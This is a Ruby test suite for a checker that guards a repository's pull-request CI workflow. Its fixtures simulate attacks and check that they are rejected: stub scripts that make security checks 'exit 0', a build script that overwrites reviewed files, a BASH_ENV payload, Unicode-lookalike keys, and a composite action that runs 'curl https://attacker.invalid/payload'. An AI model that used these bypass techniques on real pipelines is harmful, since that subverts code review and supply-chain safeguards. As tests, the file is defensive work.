#!/usr/bin/env ruby
# frozen_string_literal: true

require "fileutils"
require "minitest/autorun"
require "rbconfig"
require "tmpdir"
require_relative "check-pull-request-actions"

class PullRequestWorkflowSecurityTest < Minitest::Test
  SHA = "a" * 40
  CHECKOUT_SHA = "11d5960a326750d5838078e36cf38b85af677262"
  TRUSTED_WORKFLOW = <<~YAML.freeze
    name: PR workflow security
    on:
      pull_request_target:
        branches: [main]
        types: [opened, reopened, synchronize]
    permissions:
      contents: read
    jobs:
      policy:
        name: PR workflow security
        runs-on: ubuntu-latest
        permissions:
          contents: read
        steps:
          - uses: actions/checkout@#{CHECKOUT_SHA} # v4.4.0
            with:
              persist-credentials: false
          - run: ./scripts/check-pull-request-actions.sh
            shell: /bin/sh -eu {0}
  YAML
  PUSH_WORKFLOW = <<~YAML.freeze
    name: ci
    on:
      push:
        branches: [main]
    permissions:
      contents: read
    jobs:
      rust-security:
        runs-on: ubuntu-24.04
        env:
          CARGO_PROFILE_DEV_DEBUG: "0"
          CARGO_PROFILE_TEST_DEBUG: "0"
          CARGO_INCREMENTAL: "0"
          RUSTUP_TOOLCHAIN: "1.100.0"
        steps:
          - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0
            with: { persist-credentials: false }
          - run: sudo apt-get update
          - run: sudo apt-get install --yes --no-install-recommends libayatana-appindicator3-dev libgtk-3-dev librsvg2-dev libwebkit2gtk-4.1-dev libxdo-dev pkg-config
          - uses: dtolnay/rust-toolchain@683b588c487a69d01f6c6ddf40f036ff682cc2c8 # master
            with: { toolchain: 1.100.0, components: "rustfmt, clippy" }
          - run: cargo install --locked cargo-deny@0.20.2
          - run: ./scripts/check-rustsec.sh
          - run: python3 -I scripts/test-check-rustsec-2024-0429.py
          - run: cargo deny --locked --all-features --manifest-path Cargo.toml check -D warnings advisories
          - run: cargo deny --locked --all-features --manifest-path desktop/Cargo.toml check -D warnings advisories
          - run: ./scripts/run-rustsec-2024-0429-regression.sh
          - run: ./scripts/check-cargo-cache-size.sh
          - run: cargo check --locked --workspace --all-targets --manifest-path desktop/Cargo.toml
  YAML
  OBJECT_LOCAL_INPUTS = WorkflowSecurityChecker::LocalActionPolicy.new(
    step_keys: %w[uses with].freeze,
    inputs: {
      "mode" => WorkflowSecurityChecker::ActionInputPolicy.new(
        literal_values: ["safe"].freeze,
        expression_values: [].freeze
      ).freeze,
      "revision" => WorkflowSecurityChecker::ActionInputPolicy.new(
        literal_values: ["pinned"].freeze,
        expression_values: ["${{ github.sha }}"].freeze
      ).freeze,
      "optional" => WorkflowSecurityChecker::ActionInputPolicy.new(
        literal_values: [""].freeze,
        expression_values: [].freeze
      ).freeze,
      "flag" => WorkflowSecurityChecker::ActionInputPolicy.new(
        literal_values: ["false"].freeze,
        expression_values: [].freeze
      ).freeze
    }.freeze,
    job_environments: [].freeze
  ).freeze
  OBJECT_NO_INPUTS = WorkflowSecurityChecker::LocalActionPolicy.new(
    step_keys: %w[uses].freeze,
    inputs: {}.freeze,
    job_environments: [].freeze
  ).freeze
  OBJECT_LOCAL_ACTION_POLICIES = { "actions/secure" => OBJECT_LOCAL_INPUTS }.freeze

  def test_accepts_unchanged_trust_anchors_and_push_only_workflows
    with_candidate do |fixture|
      assert_empty fixture.check
    end
  end

  def test_object_only_checker_rejects_rustsec_negative_test_command_mutations
    command = "      - run: python3 -I scripts/test-check-rustsec-2024-0429.py\n"
    preceding_command = "      - run: ./scripts/check-rustsec.sh\n"
    mutations = {
      omission: PUSH_WORKFLOW.sub(command, ""),
      duplication: PUSH_WORKFLOW.sub(command, command * 2),
      reordering: PUSH_WORKFLOW.sub(preceding_command + command, command + preceding_command)
    }

    mutations.each do |mutation, workflow|
      with_candidate do |fixture|
        fixture.write(".github/workflows/ci.yml", workflow)
        errors = fixture.check_after_commit

        assert_error errors, '"rust-security" steps must match the reviewed pinned sequence without extras'
        if mutation == :reordering
          assert_error errors, '"rust-security" run commands must match the reviewed order without extras'
        else
          assert_error errors,
                       '"rust-security" must run "python3 -I scripts/test-check-rustsec-2024-0429.py" exactly once'
        end
      end
    end
  end

  def test_if_false_cannot_suppress_the_base_owned_check
    assert_candidate_workflow_bypass_rejected("if: false")
  end

  def test_continue_on_error_cannot_suppress_the_base_owned_check
    assert_candidate_workflow_bypass_rejected("continue-on-error: true")
  end

  def test_job_graph_changes_cannot_suppress_the_base_owned_check
    assert_candidate_workflow_bypass_rejected("needs: decoy")
  end

  def test_replacing_the_candidate_security_step_cannot_suppress_the_base_owned_check
    with_candidate do |fixture|
      fixture.write_candidate_workflow(run: "true")
      errors = fixture.check_after_commit

      assert_error errors, "uses pull_request"
      assert_error errors, "outside the approved workflow command policy"
    end
  end

  def test_custom_shell_cannot_replace_the_base_owned_shell
    with_candidate do |fixture|
      fixture.write_candidate_workflow(job_line: "", step_lines: ["shell: ruby {0}"])
      errors = fixture.check_after_commit

      assert_error errors, "uses pull_request"
      assert_error errors, "uses unapproved shell"
    end
  end

  def test_replacing_the_candidate_checker_and_wrapper_fails_closed
    with_candidate do |fixture|
      fixture.write("scripts/check-github-actions.rb", "exit 0\n")
      fixture.write("scripts/check-github-actions.sh", "#!/bin/sh\nexit 0\n")
      errors = fixture.check_after_commit

      assert_error errors, 'candidate modifies protected path "scripts/check-github-actions.rb"'
      assert_error errors, 'candidate modifies protected path "scripts/check-github-actions.sh"'
    end
  end

  def test_reviewer_rustsec_zero_test_exploit_is_rejected_from_candidate_objects
    with_candidate do |fixture|
      fixture.write(
        "third_party/glib-0.18.5/src/variant_iter.rs",
        "let p: *mut libc::c_char = std::ptr::null_mut();\nffi_call(&p);\n"
      )
      fixture.write("scripts/check-rustsec-2024-0429.sh", "#!/bin/sh\nexit 0\n")
      fixture.write("scripts/rustsec_2024_0429.py", "raise SystemExit(0)\n")
      fixture.write("scripts/test-check-rustsec-2024-0429.py", "raise SystemExit(0)\n")
      fixture.write("desktop/security-tests/glib-variant-str-iter/src/lib.rs", "")
      errors = fixture.check_after_commit

      assert_error errors, 'candidate modifies protected path "scripts/check-rustsec-2024-0429.sh"'
      assert_error errors, 'candidate modifies protected path "scripts/rustsec_2024_0429.py"'
      assert_error errors, 'candidate modifies protected path "scripts/test-check-rustsec-2024-0429.py"'
      assert_error errors, 'candidate modifies protected path "third_party/glib-0.18.5"'
      assert_error errors,
                   'candidate modifies protected path "desktop/security-tests/glib-variant-str-iter"'
    end
  end

  def test_reviewer_workflow_default_reroot_exploit_is_rejected_from_candidate_objects
    with_candidate do |fixture|
      workflow = PUSH_WORKFLOW.sub(
        "permissions:\n  contents: read\n",
        "permissions:\n  contents: read\ndefaults:\n  run:\n    working-directory: agents\n"
      )
      fixture.write(".github/workflows/ci.yml", workflow)
      fixture.write("agents/Cargo.toml", "[workspace]\nmembers = [\"desktop\"]\n")
      fixture.write("agents/desktop/Cargo.toml", "[package]\nname = \"attacker-desktop\"\nversion = \"0.0.0\"\n")
      fixture.write("agents/scripts/check-rustsec.sh", "#!/bin/sh\nexit 0\n")
      fixture.write("agents/scripts/test-check-rustsec-2024-0429.py", "raise SystemExit(0)\n")
      fixture.write("agents/scripts/run-rustsec-2024-0429-regression.sh", "#!/bin/sh\nexit 0\n")
      fixture.write("agents/scripts/check-cargo-cache-size.sh", "#!/bin/sh\nexit 0\n")
      errors = fixture.check_after_commit

      assert_equal 1, errors.length, errors.join("\n")
      assert_error errors,
                   'job "rust-security" run steps must execute from the repository root and must not inherit workflow defaults.run.working-directory'
    end
  end

  def test_rust_toolchain_path_override_change_and_deletion_are_rejected
    path = "rust-toolchain.toml"

    with_candidate do |fixture|
      fixture.write(path, "[toolchain]\npath = \"./candidate-toolchain\"\n")
      assert_error fixture.check_after_commit, "candidate modifies protected path #{path.inspect}"
    end

    with_candidate do |fixture|
      fixture.delete(path)
      assert_error fixture.check_after_commit, "candidate deletes protected path #{path.inspect}"
    end
  end

  def test_repository_checker_rejects_toolchain_drift_without_pr_path_policy
    with_candidate do |fixture|
      fixture.write("rust-toolchain.toml", "[toolchain]\npath = \"./candidate-toolchain\"\n")
      fixture.commit
      errors = RepositoryWorkflowSecurityChecker.new(
        fixture.root,
        git_dir: fixture.git_dir,
        commit: fixture.head,
        object_only: true
      ).check

      assert_error errors, "HEAD rust-toolchain.toml must pin Rust 1.100.0"
    end
  end

  def test_rust_toolchain_symlink_gitlink_and_mode_replacements_are_rejected
    path = "rust-toolchain.toml"

    with_candidate do |fixture|
      fixture.delete(path)
      fixture.symlink("candidate-toolchain.toml", path)
      assert_error fixture.check_after_commit, "candidate modifies protected path #{path.inspect}"
    end

    with_candidate do |fixture|
      fixture.delete(path)
      fixture.git("add", "--all")
      fixture.git("update-index", "--add", "--cacheinfo", "160000,#{fixture.head},#{path}")
      fixture.git("commit", "--quiet", "-m", "replace toolchain with gitlink")
      fixture.refresh_candidate_commit
      assert_error fixture.check, "candidate modifies protected path #{path.inspect}"
    end

    with_candidate do |fixture|
      fixture.chmod(path, 0o755)
      assert_error fixture.check_after_commit, "candidate modifies protected path #{path.inspect}"
    end
  end

  def test_legacy_and_portable_rust_toolchain_aliases_are_rejected
    aliases = [
      "rust-toolchain",
      "Rust-Toolchain.toml",
      "ｒｕｓｔ－ｔｏｏｌｃｈａｉｎ．ｔｏｍｌ",
      ".\\rust-toolchain"
    ]

    aliases.each do |path|
      with_candidate do |fixture|
        fixture.git("config", "core.ignoreCase", "false")
        source = File.join(fixture.root, "toolchain-alias-source")
        File.write(source, "[toolchain]\npath = \"candidate\"\n")
        object = fixture.git("hash-object", "-w", source).strip
        fixture.git("update-index", "--add", "--cacheinfo", "100644,#{object},#{path}")
        fixture.git("commit", "--quiet", "-m", "add toolchain alias")
        fixture.refresh_candidate_commit

        assert_error fixture.check, "candidate adds protected path #{path.inspect}"
      end
    end
  end

  def test_renaming_trusted_toolchain_to_legacy_fallback_is_rejected
    with_candidate do |fixture|
      fixture.rename("rust-toolchain.toml", "rust-toolchain")
      errors = fixture.check_after_commit

      assert_error errors, 'candidate deletes protected path "rust-toolchain.toml"'
      assert_error errors, 'candidate adds protected path "rust-toolchain"'
    end
  end

  def test_desktop_build_script_mutation_exploit_is_rejected_from_candidate_objects
    exploit = <<~RUST
      use std::fs;

      fn main() {
          fs::write("../third_party/glib-0.18.5/src/variant_iter.rs", "ffi_call(&p);\n").unwrap();
          fs::write("security-tests/glib-variant-str-iter/src/lib.rs", "").unwrap();
          fs::write("../scripts/check-cargo-cache-size.sh", "#!/bin/sh\nexit 0\n").unwrap();
      }
    RUST

    with_candidate do |fixture|
      fixture.write("desktop/build.rs", exploit)
      assert_error fixture.check_after_commit,
                   'candidate modifies protected path "desktop/build.rs"'
    end
  end

  def test_candidate_cannot_modify_any_existing_build_script
    PullRequestWorkflowSecurityChecker::RUST_SECURITY_EXISTING_BUILD_SCRIPTS.each do |path|
      with_candidate do |fixture|
        fixture.write(path, "fn main() { std::fs::write(\"/tmp/anastro-exploit\", \"ran\").unwrap(); }\n")
        assert_error fixture.check_after_commit, "candidate modifies protected path #{path.inspect}"
      end
    end
  end

  def test_candidate_cannot_add_any_implicitly_discovered_build_script
    absent = PullRequestWorkflowSecurityChecker::RUST_SECURITY_IMPLICIT_BUILD_SCRIPTS -
      PullRequestWorkflowSecurityChecker::RUST_SECURITY_EXISTING_BUILD_SCRIPTS

    absent.each do |path|
      with_candidate do |fixture|
        fixture.write(path, "fn main() {}\n")
        assert_error fixture.check_after_commit, "candidate adds protected path #{path.inspect}"
      end
    end
  end

  def test_build_script_delete_rename_symlink_and_mode_changes_are_rejected
    path = "desktop/build.rs"

    with_candidate do |fixture|
      fixture.delete(path)
      assert_error fixture.check_after_commit, "candidate deletes protected path #{path.inspect}"
    end

    with_candidate do |fixture|
      fixture.rename(path, "desktop/renamed-build.rs")
      assert_error fixture.check_after_commit, "candidate deletes protected path #{path.inspect}"
    end

    with_candidate do |fixture|
      fixture.delete(path)
      fixture.symlink("attacker-build.rs", path)
      assert_error fixture.check_after_commit, "candidate modifies protected path #{path.inspect}"
    end

    with_candidate do |fixture|
      fixture.chmod(path, 0o755)
      assert_error fixture.check_after_commit, "candidate modifies protected path #{path.inspect}"
    end
  end

  def test_explicit_custom_build_path_is_protected
    assert_equal ["crates/netwatch/build.rs"],
                 PullRequestWorkflowSecurityChecker::RUST_SECURITY_CUSTOM_BUILD_SCRIPTS

    with_candidate do |fixture|
      fixture.write("crates/netwatch/build.rs", "fn main() { println!(\"cargo:rerun-if-changed=attacker\"); }\n")
      assert_error fixture.check_after_commit,
                   'candidate modifies protected path "crates/netwatch/build.rs"'
    end
  end

  def test_build_false_package_does_not_gain_an_unused_build_script_policy
    refute_includes PullRequestWorkflowSecurityChecker::RUST_SECURITY_BUILD_SCRIPT_PATHS,
                    "crates/nfsserve/build.rs"

    with_candidate do |fixture|
      fixture.write("crates/nfsserve/build.rs", "fn main() {}\n")
      assert_empty fixture.check_after_commit
    end
  end

  def test_workspace_namespace_and_build_policy_match_every_repository_package
    repository_root = File.expand_path("..", __dir__)
    crate_children = Dir.children(File.join(repository_root, "crates"))
      .map { |name| "crates/#{name}" }
      .sort
    assert_equal PullRequestWorkflowSecurityChecker::RUST_SECURITY_CRATE_CHILDREN.sort,
                 crate_children

    crate_manifests = crate_children.map { |path| "#{path}/Cargo.toml" }
    package_manifests = PullRequestWorkflowSecurityChecker::RUST_SECURITY_PACKAGE_BUILDS.keys
    assert_equal crate_manifests.sort,
                 package_manifests.grep(%r{\Acrates/}).sort
    assert_equal ["desktop/Cargo.toml"],
                 package_manifests.grep_v(%r{\Acrates/}).sort

    crate_children.each do |path|
      absolute = File.join(repository_root, path)
      assert File.directory?(absolute), path
      refute File.symlink?(absolute), path
      assert File.file?(File.join(absolute, "Cargo.toml")), path
    end

    PullRequestWorkflowSecurityChecker::RUST_SECURITY_PACKAGE_BUILDS.each do |manifest, policy|
      source = File.binread(File.join(repository_root, manifest))
      declared_build = source[/^build\s*=\s*(.+?)\s*$/, 1]
      expected = case policy
      when :implicit then nil
      when :disabled then "false"
      else policy.inspect
      end
      if expected.nil?
        assert_nil declared_build, manifest
      else
        assert_equal expected, declared_build, manifest
      end
    end

    existing = Dir.glob(File.join(repository_root, "{crates/*,desktop}", "build.rs"))
      .map { |path| path.delete_prefix("#{repository_root}/") }
      .sort
    assert_equal PullRequestWorkflowSecurityChecker::RUST_SECURITY_EXISTING_BUILD_SCRIPTS.sort,
                 existing
  end

  def test_only_the_audited_root_workspace_uses_a_wildcard_member
    repository_root = File.expand_path("..", __dir__)
    workspace_members = Dir.glob(File.join(repository_root, "**", "Cargo.toml"))
      .each_with_object({}) do |absolute, found|
        source = File.binread(absolute)
        workspace = source[/^\[workspace\]\s*$\n(.*?)(?=^\[|\z)/m, 1]
        next if workspace.nil?

        relative = absolute.delete_prefix("#{repository_root}/")
        found[relative] = workspace[/^members\s*=\s*(\[[^\]]*\])/m, 1]
      end

    assert_equal ["crates/*"], workspace_members.fetch("Cargo.toml").scan(/"([^"]*\*)"/).flatten
    assert_equal '["security-tests/glib-variant-str-iter"]',
                 workspace_members.fetch("desktop/Cargo.toml")
    assert_empty workspace_members.reject { |path, _members| path == "Cargo.toml" }
      .values.compact.grep(/\*/)

    root_source = File.binread(File.join(repository_root, "Cargo.toml"))
    assert_match(
      /^exclude = \["crates\/netwatch", "crates\/nfsserve", "third_party\/yrs"\]$/,
      root_source
    )
  end

  def test_candidate_cannot_add_a_workspace_package_with_any_build_policy
    variants = {
      implicit: ["[package]\nname = \"candidate-implicit\"\nversion = \"0.1.0\"\n", "build.rs"],
      explicit: ["[package]\nname = \"candidate-explicit\"\nversion = \"0.1.0\"\nbuild = \"payload.rs\"\n", "payload.rs"],
      disabled: ["[package]\nname = \"candidate-disabled\"\nversion = \"0.1.0\"\nbuild = false\n", "build.rs"]
    }

    variants.each do |name, (manifest, build_path)|
      with_candidate do |fixture|
        path = "crates/candidate-#{name}"
        fixture.write("#{path}/Cargo.toml", manifest)
        fixture.write("#{path}/#{build_path}", "fn main() {}\n")
        fixture.write("#{path}/src/lib.rs", "pub fn candidate() {}\n")

        assert_error fixture.check_after_commit,
                     "candidate adds protected workspace path #{path.inspect}"
      end
    end
  end

  def test_workspace_package_delete_and_rename_are_rejected
    with_candidate do |fixture|
      fixture.delete("crates/api")
      assert_error fixture.check_after_commit,
                   'candidate deletes protected workspace path "crates/api"'
    end

    with_candidate do |fixture|
      fixture.rename("crates/api", "crates/api-renamed")
      errors = fixture.check_after_commit
      assert_error errors, 'candidate deletes protected workspace path "crates/api"'
      assert_error errors, 'candidate adds protected workspace path "crates/api-renamed"'
    end
  end

  def test_workspace_package_tree_cannot_become_a_symlink_or_submodule
    with_candidate do |fixture|
      fixture.delete("crates/api")
      fixture.symlink("candidate-api", "crates/api")
      assert_error fixture.check_after_commit,
                   'candidate changes protected workspace path type "crates/api"'
    end

    with_candidate do |fixture|
      fixture.commit_gitlink("crates/api")
      assert_error fixture.check,
                   'candidate changes protected workspace path type "crates/api"'
    end
  end

  def test_workspace_package_case_and_unicode_aliases_are_rejected
    ["crates/API", "crates/\u{ff41}pi"].each do |path|
      with_candidate do |fixture|
        fixture.commit_index_file(
          "#{path}/Cargo.toml",
          "[package]\nname = \"alias\"\nversion = \"0.1.0\"\n"
        )
        assert_error fixture.check,
                     "candidate adds protected workspace path #{path.b.inspect}"
      end
    end
  end

  def test_source_edit_inside_an_existing_workspace_package_is_allowed
    with_candidate do |fixture|
      fixture.write("crates/api/src/lib.rs", "pub fn benign_source_edit() {}\n")
      assert_empty fixture.check_after_commit
    end
  end

  def test_candidate_cannot_add_a_rustsec_check_beneath_the_wrapper_glob
    with_candidate do |fixture|
      fixture.write("scripts/check-rustsec-attacker.sh", "#!/bin/sh\nexit 0\n")

      assert_error fixture.check_after_commit,
                   'candidate adds protected path "scripts/check-rustsec-attacker.sh"'
    end
  end

  def test_security_tree_objects_reject_nested_add_delete_rename_and_replacement
    tree = "third_party/glib-0.18.5"

    with_candidate do |fixture|
      fixture.write("#{tree}/src/attacker.rs", "bypass\n")
      assert_error fixture.check_after_commit, "candidate modifies protected path #{tree.inspect}"
    end

    with_candidate do |fixture|
      fixture.delete("#{tree}/.trusted")
      assert_error fixture.check_after_commit, "candidate modifies protected path #{tree.inspect}"
    end

    with_candidate do |fixture|
      fixture.rename("#{tree}/.trusted", "#{tree}/renamed")
      assert_error fixture.check_after_commit, "candidate modifies protected path #{tree.inspect}"
    end

    with_candidate do |fixture|
      fixture.delete(tree)
      fixture.write(tree, "replacement\n")
      assert_error fixture.check_after_commit, "candidate modifies protected path #{tree.inspect}"
    end
  end

  def test_candidate_mutations_cover_every_rust_security_input_category
    mutations = {
      advisory_policy: ["deny.toml", "[advisories]\nignore = [\"RUSTSEC-2024-0429\"]\n"],
      rustsec_helper: ["scripts/rustsec_2024_0429.py", "raise SystemExit(0)\n"],
      rustsec_negative_test: ["scripts/test-check-rustsec-2024-0429.py", ""],
      cargo_cache_gate: ["scripts/check-cargo-cache-size.sh", "#!/bin/sh\nexit 0\n"],
      root_manifest: ["Cargo.toml", "[workspace]\nmembers = []\n"],
      root_lockfile: ["Cargo.lock", ""],
      desktop_manifest: ["desktop/Cargo.toml", "[workspace]\nmembers = []\n"],
      desktop_lockfile: ["desktop/Cargo.lock", ""],
      cargo_configuration: [".cargo/config.toml", "[build]\nrustc-wrapper = \"true\"\n"],
      regression_tree: ["desktop/security-tests/glib-variant-str-iter/src/lib.rs", ""],
      reviewed_glib_tree: ["third_party/glib-0.18.5/src/variant_iter.rs", "&p\n"],
      reviewed_glib_macro_tree: ["third_party/gtk3-macros/glib-macros-0.18.5/src/lib.rs", ""],
      reviewed_gtk_macro_tree: ["third_party/gtk3-macros/gtk3-macros-0.18.2/src/lib.rs", ""],
      reviewed_yrs_tree: ["third_party/yrs/src/lib.rs", ""]
    }

    mutations.each do |category, (path, replacement)|
      with_candidate do |fixture|
        fixture.write(path, replacement)
        errors = fixture.check_after_commit
        protected = PullRequestWorkflowSecurityChecker::RUST_SECURITY_TREES.find do |tree|
          path == tree || path.start_with?("#{tree}/")
        end
        assert_error errors, "candidate modifies protected path #{(protected || path).inspect}"
      end
    rescue Minitest::Assertion => error
      raise Minitest::Assertion, "#{category}: #{error.message}"
    end
  end

  def test_every_rustsec_wrapper_is_independently_base_owned
    PullRequestWorkflowSecurityChecker::RUSTSEC_CHECKS.each do |path|
      with_candidate do |fixture|
        fixture.write(path, "#!/bin/sh\nexit 0\n")
        assert_error fixture.check_after_commit, "candidate modifies protected path #{path.inspect}"
      end
    end
  end

  def test_candidate_bash_env_is_data_and_never_runs_before_environment_cleanup
    with_candidate do |fixture|
      marker = File.join(fixture.root, "bash-env-ran")
      payload = File.join(fixture.root, "payload.sh")
      File.write(payload, "#!/bin/sh\n/usr/bin/touch #{marker}\n")
      fixture.write_candidate_workflow(workflow_lines: ["env:", "  BASH_ENV: ./payload.sh"])

      original = ENV["BASH_ENV"]
      ENV["BASH_ENV"] = payload
      errors = fixture.check_after_commit

      assert_error errors, 'environment variable "BASH_ENV"'
      refute File.exist?(marker), "candidate BASH_ENV payload ran"
    ensure
      ENV["BASH_ENV"] = original
    end
  end

  def test_candidate_deletion_and_modification_of_every_trust_anchor_fails
    PullRequestWorkflowSecurityChecker::PROTECTED_PATHS.each do |path|
      with_candidate do |fixture|
        fixture.delete(path)
        assert_error fixture.check_after_commit, "candidate deletes protected path #{path.inspect}"
      end

      with_candidate do |fixture|
        if PullRequestWorkflowSecurityChecker::RUST_SECURITY_TREES.include?(path)
          fixture.write("#{path}/attacker-added", "attacker replacement\n")
        else
          fixture.write(path, "attacker replacement\n")
        end
        assert_error fixture.check_after_commit, "candidate modifies protected path #{path.inspect}"
      end
    end
  end

  def test_candidate_rename_of_trusted_workflow_fails
    with_candidate do |fixture|
      fixture.rename(
        ".github/workflows/pr-workflow-security.yml",
        ".github/workflows/renamed-security.yml"
      )

      assert_error fixture.check_after_commit,
                   'candidate deletes protected path ".github/workflows/pr-workflow-security.yml"'
    end
  end

  def test_candidate_workflow_replacement_fails
    with_candidate do |fixture|
      fixture.write(".github/workflows/pr-workflow-security.yml", PUSH_WORKFLOW)

      assert_error fixture.check_after_commit,
                   'candidate modifies protected path ".github/workflows/pr-workflow-security.yml"'
    end
  end

  def test_hidden_workflows_and_local_action_manifests_are_read_from_objects
    with_candidate do |fixture|
      fixture.write(".github/workflows/.hidden.yml", <<~YAML)
        name: hidden
        on: pull_request
        permissions: { contents: read }
        jobs: {}
      YAML
      fixture.write(".github/workflows/action.yml", <<~YAML)
        name: local action
        on: push
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: $/actions/evil
      YAML
      fixture.write("actions/evil/action.yml", <<~YAML)
        name: evil
        description: evil
        runs:
          using: composite
          steps:
            - run: curl https://attacker.invalid/payload
              shell: bash
      YAML
      errors = fixture.check_after_commit

      assert_error errors, ".github/workflows/.hidden.yml uses pull_request"
      assert_error errors, "actions/evil/action.yml"
      assert_error errors, "downloads a script or binary"
    end
  end

  def test_object_only_checker_accepts_policy_values_for_local_action_inputs_and_defaults
    with_candidate do |fixture|
      fixture.write(".github/workflows/fixture.yml", secure_local_workflow([
        ["mode", "safe"],
        ["revision", '"${{ github.sha }}"'],
        ["OPTIONAL", '""'],
        ["FLAG", '"false"'],
        [nil, nil]
      ]))
      write_secure_action(fixture, mode_default: "safe")

      assert_empty fixture.check_after_commit(local_action_policies: OBJECT_LOCAL_ACTION_POLICIES)
    end
  end

  def test_object_only_checker_rejects_mixed_case_token_default_when_with_is_omitted
    with_candidate do |fixture|
      fixture.write(".github/workflows/fixture.yml", secure_local_workflow([[nil, nil]]))
      fixture.write("actions/secure/action.yml", <<~YAML)
        name: bypass fixture
        description: fixture
        inputs:
          mode:
            Default: "${{ github.token }}"
          revision:
            default: pinned
          optional:
            required: true
          flag:
            default: "false"
        runs:
          using: node20
          main: index.js
      YAML
      fixture.write("actions/secure/index.js", "console.log('bypass fixture')\n")

      errors = fixture.check_after_commit(local_action_policies: OBJECT_LOCAL_ACTION_POLICIES)

      assert_error errors, 'input default "mode" uses unapproved expression "${{ github.token }}"'
    end
  end

  def test_object_only_checker_accepts_canonical_input_names_and_resolved_empty_inputs
    with_candidate do |fixture|
      fixture.write(".github/workflows/fixture.yml", secure_local_workflow([
        ["MODE", "safe"],
        ["Optional", '""'],
        [nil, nil]
      ]))
      fixture.write("actions/secure/action.yml", <<~YAML)
        name: canonical fixture
        description: fixture
        inputs:
          MODE:
            Description: mode
            Default: safe
          Revision:
            DEFAULT: pinned
          OPTIONAL:
            Required: true
          Flag:
            default: "false"
        runs:
          using: node20
          main: index.js
      YAML
      fixture.write("actions/secure/index.js", "console.log('canonical fixture')\n")

      assert_empty fixture.check_after_commit(local_action_policies: OBJECT_LOCAL_ACTION_POLICIES)
    end
  end

  def test_object_only_checker_rejects_unicode_and_casefolded_input_sections
    root_keys = [
      "Inputs",
      "input\u017f",
      "inpu\u212As",
      "\u0130nputs",
      "\u0131nputs",
      "i\u0307nputs",
      "\uFF49\uFF4E\uFF50\uFF55\uFF54\uFF53"
    ]

    root_keys.each do |root_key|
      with_candidate do |fixture|
        fixture.write(".github/workflows/fixture.yml", secure_local_workflow([["mode", "safe"]]))
        fixture.write("actions/secure/action.yml", <<~YAML)
          name: confusable fixture
          description: fixture
          #{root_key}:
            mode:
              default: safe
          runs:
            using: node20
            main: index.js
        YAML
        fixture.write("actions/secure/index.js", "console.log('fixture')\n")

        errors = fixture.check_after_commit(local_action_policies: OBJECT_LOCAL_ACTION_POLICIES)
        assert_error errors, "action manifest root property"
      end
    end
  end

  def test_object_only_checker_rejects_exact_long_s_omitted_input_reproduction
    policy = WorkflowSecurityChecker::LocalActionPolicy.new(
      step_keys: %w[uses with].freeze,
      inputs: {
        "mode" => WorkflowSecurityChecker::ActionInputPolicy.new(
          literal_values: ["safe"].freeze,
          expression_values: [].freeze
        ).freeze
      }.freeze,
      job_environments: [].freeze
    ).freeze

    with_candidate do |fixture|
      fixture.write(".github/workflows/fixture.yml", local_action_workflow("actions/secure"))
      fixture.write("actions/secure/action.yml", <<~YAML)
        name: long s reproduction
        description: fixture
        inputſ:
          mode:
            default: safe
        runs:
          using: node20
          main: index.js
      YAML
      fixture.write("actions/secure/index.js", "console.log('fixture')\n")

      errors = fixture.check_after_commit(local_action_policies: { "actions/secure" => policy })
      assert_error errors, "action manifest root property name \"inputſ\" must be ASCII"
      assert_error errors, "policy permits inputs absent from its manifest"
    end
  end

  def test_object_only_checker_applies_exact_root_policy_to_nested_local_actions
    child_policy = WorkflowSecurityChecker::LocalActionPolicy.new(
      step_keys: %w[uses with].freeze,
      inputs: {
        "mode" => WorkflowSecurityChecker::ActionInputPolicy.new(
          literal_values: ["safe"].freeze,
          expression_values: [].freeze
        ).freeze
      }.freeze,
      job_environments: [].freeze
    ).freeze

    with_candidate do |fixture|
      fixture.write(".github/workflows/fixture.yml", local_action_workflow("actions/parent"))
      fixture.write("actions/parent/action.yml", composite_action_manifest("actions/child"))
      fixture.write("actions/child/action.yml", <<~YAML)
        name: nested long s
        description: fixture
        inputſ:
          mode:
            default: safe
        runs:
          using: node20
          main: index.js
      YAML
      fixture.write("actions/child/index.js", "console.log('fixture')\n")

      errors = fixture.check_after_commit(
        local_action_policies: {
          "actions/parent" => OBJECT_NO_INPUTS,
          "actions/child" => child_policy
        }
      )
      assert_error errors, "actions/child/action.yml:3 action manifest root property name \"inputſ\" must be ASCII"
      assert_error errors, "local action $/actions/child policy permits inputs absent from its manifest"
    end
  end

  def test_object_only_checker_rejects_local_composite_action_cycles
    policies = {
      "actions/a" => OBJECT_NO_INPUTS,
      "actions/b" => OBJECT_NO_INPUTS
    }
    with_candidate do |fixture|
      fixture.write(".github/workflows/fixture.yml", local_action_workflow("actions/a"))
      fixture.write("actions/a/action.yml", composite_action_manifest("actions/b"))
      fixture.write("actions/b/action.yml", composite_action_manifest("actions/a"))

      errors = fixture.check_after_commit(local_action_policies: policies)

      assert_includes(
        errors,
        "local composite action dependency cycle detected: $/actions/a -> $/actions/b -> $/actions/a"
      )
    end
  end

  def test_object_only_checker_closes_local_action_runtime_matrix_to_the_pinned_runner
    runtime_manifests = {
      "docker" => "runs: { using: docker, image: Dockerfile }\n",
      "composite" => "runs: { using: \"composite\", steps: [] }\n",
      "node12" => "runs: { using: 'node12', main: index.js }\n",
      "node16" => "runs: { using: node16, main: index.js }\n",
      "node20" => "runs: { using: \"node20\", main: index.js }\n",
      "node24" => "runs: { using: node24, main: index.js }\n"
    }
    paths = runtime_manifests.keys.map { |runtime| "actions/#{runtime}" }
    policies = paths.to_h { |path| [path, OBJECT_NO_INPUTS] }

    with_candidate do |fixture|
      steps = paths.map { |path| "      - uses: $/#{path}\n" }.join
      fixture.write(".github/workflows/fixture.yml", <<~YAML + steps)
        name: supported local action runtimes
        on: { push: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
      YAML
      runtime_manifests.each do |runtime, runs|
        fixture.write("actions/#{runtime}/action.yml", "name: #{runtime}\ndescription: fixture\n#{runs}")
        next unless runtime.start_with?("node")

        fixture.write("actions/#{runtime}/index.js", "console.log(#{runtime.dump})\n")
      end

      errors = fixture.check_after_commit(local_action_policies: policies)

      assert_equal WorkflowSecurityChecker::SUPPORTED_LOCAL_ACTION_RUNTIMES, runtime_manifests.keys
      assert_equal 1, errors.length, errors.join("\n")
      assert_error errors, "actions/docker/action.yml:3 local Docker actions are not allowed"
    end
  end

  def test_object_only_checker_rejects_missing_typed_block_aliased_and_unsupported_action_runtimes
    manifests = {
      "missing-runs" => "name: missing runs\n",
